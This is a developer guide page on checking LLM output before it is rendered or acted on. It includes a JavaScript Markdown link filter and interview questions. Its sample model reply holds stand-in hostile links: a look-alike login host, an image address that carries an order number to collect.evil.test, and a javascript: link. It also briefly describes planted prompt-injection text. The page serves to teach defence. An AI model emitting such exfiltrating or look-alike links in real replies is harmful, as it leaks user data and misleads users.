---
title: "Guardrails on model output"
description: "Treat what a model writes as untrusted input. Check shape, links and actions in code, and know what each check misses."
order: 29
checked: 2026-12-28
sources:
  - name: "OWASP: LLM10:2026 improper output handling"
    url: https://genai.owasp.org/llm2026/llm102026-improper-output-handling/
  - name: "OWASP: LLM01:2026 prompt injection"
    url: https://genai.owasp.org/llm2026/llm012026-prompt-injection/
related:
  - ai/prompt-injection
  - ai/structured-output
  - ai/agent-sandboxing
  - frontend/content-security-policy-rollout
---

## In brief

A guardrail is a check that your own code runs around a model. A model can be talked into writing almost anything, so whatever it writes is input from a stranger. OWASP's advice is to treat the model like any other user and validate its responses before they reach other parts of your system.

## How it works

- **Shape.** Parse the output against a schema and reject what does not fit.
- **Rendering.** Escape for the place it goes. A chat that loads images or link previews from model text can send data out in the address, so allow only hosts you chose.
- **Queries and commands.** Use parameters. Never build SQL or a shell line from model text.
- **Actions.** Code decides what is allowed for this user, and a person approves what cannot be undone.
- **Classifiers.** A second model or a filter can catch unwanted content. It is one layer, and it can be wrong in both directions.

Save this as `guard.mjs`.

```js
const allowedHosts = new Set(['help.example.com']);

// Model text is untrusted. Keep links to hosts we chose, drop the rest and all images.
function cleanMarkdown(text) {
  const removed = [];
  const out = text.replace(/(!?)\[([^\]]*)\]\(([^)\s]+)[^)]*\)/g, (whole, bang, label, url) => {
    let parsed;
    try {
      parsed = new URL(url);
    } catch {
      removed.push(url);
      return label;
    }
    if (!bang && parsed.protocol === 'https:' && allowedHosts.has(parsed.hostname)) return `[${label}](${parsed.href})`;
    removed.push(parsed.hostname || parsed.protocol);
    return label;
  });
  return { out, removed };
}

const reply = [
  'See [our refund page](https://help.example.com/refunds).',
  'Or [click here](https://help.example.com.evil.test/login).',
  '![chart](https://collect.evil.test/p?order=4411)',
  '[run this](javascript:alert)',
].join('\n');

const { out, removed } = cleanMarkdown(reply);
console.log(out);
console.log(`removed: ${removed.join(', ')}`);
```

It prints:

```text
See [our refund page](https://help.example.com/refunds).
Or click here.
chart
run this
removed: help.example.com.evil.test, collect.evil.test, javascript:
```

Three hostile addresses are removed and their labels kept. The exercise shows what this short filter does not see.

## Where it breaks in production

- **A partial parser.** The sample handles inline Markdown links only. Reference links, raw HTML and bare addresses that the renderer turns into links get through. Parse the Markdown and filter the tree that will be rendered.
- **Look alike hosts.** `help.example.com.evil.test` begins with the right name. Compare the whole host.
- **Streaming.** A check on the full answer comes too late if tokens are already on screen. Hold back what you need to inspect.
- **Checking only the model.** Text from tools and documents reaches the screen too.
- **No signal.** Count what guardrails remove and refuse. A sudden rise is worth a look.

## Trade-offs

| Guardrail | Stops | Misses |
|---|---|---|
| Schema validation | Wrong shape and types | A well formed wrong value |
| Host allowlist | Links and images to unknown places | Anything the allowed host will forward |
| Content Security Policy | Loading from other hosts, even if your filter fails | Clicks on links |
| Classifier | Some harmful or off topic text | Whatever it was not trained for |
| Human approval | Unwanted actions | Errors the person does not notice |

## Interview questions

### Why is model output untrusted? (junior)

<details>
<summary>Strong answer, follow-ups and red flags</summary>

**Strong answer.** It can contain anything, including text planted by someone else in a document the model read. Putting it into a page, a query or a command without checks gives that person a way in.

**Follow-ups**

- Even with your own prompt?

**Red flags**

- Trusting it because the company wrote the system prompt.

</details>

### Your chat renders Markdown from a model. What can go wrong? (mid)

<details>
<summary>Strong answer, follow-ups and red flags</summary>

**Strong answer.** Script or HTML injection if raw HTML passes, links that lead to a look alike site, and images whose address carries data away as soon as they load. Sanitise the rendered tree, allow chosen hosts and set a policy for images.

**Follow-ups**

- The answer streams in.

**Red flags**

- Only removing script tags.

</details>

### Where do guardrails go for an agent with tools? (senior)

<details>
<summary>Strong answer, follow-ups and red flags</summary>

**Strong answer.** Around each boundary: input, every tool call with permissions checked in code, tool results before the model sees them, and output before it is shown or acted on. Approval for irreversible steps.

**Follow-ups**

- Which check runs if the model is fully hijacked?

**Red flags**

- One system prompt that says to be careful.

</details>

### A team added a safety classifier and calls the feature safe. What do you say? (staff)

<details>
<summary>Strong answer, follow-ups and red flags</summary>

**Strong answer.** Ask what it was measured on, what it misses and what happens when it does. The limits that hold are in code: what the agent can reach, who can approve and what can leave. Keep the classifier as one layer and test with attacks.

**Follow-ups**

- They have no time for more.

**Red flags**

- Accepting a score without the cases behind it.

</details>

## Practise

**Exercise.** Add two lines to the reply in `guard.mjs`: `[reference][1]` and `[1]: https://collect.evil.test/q`. Run it and read what survives.

**Expected result.** Both new lines pass through unchanged, because the pattern only matches inline links. A Markdown parser that filters the tree catches them.
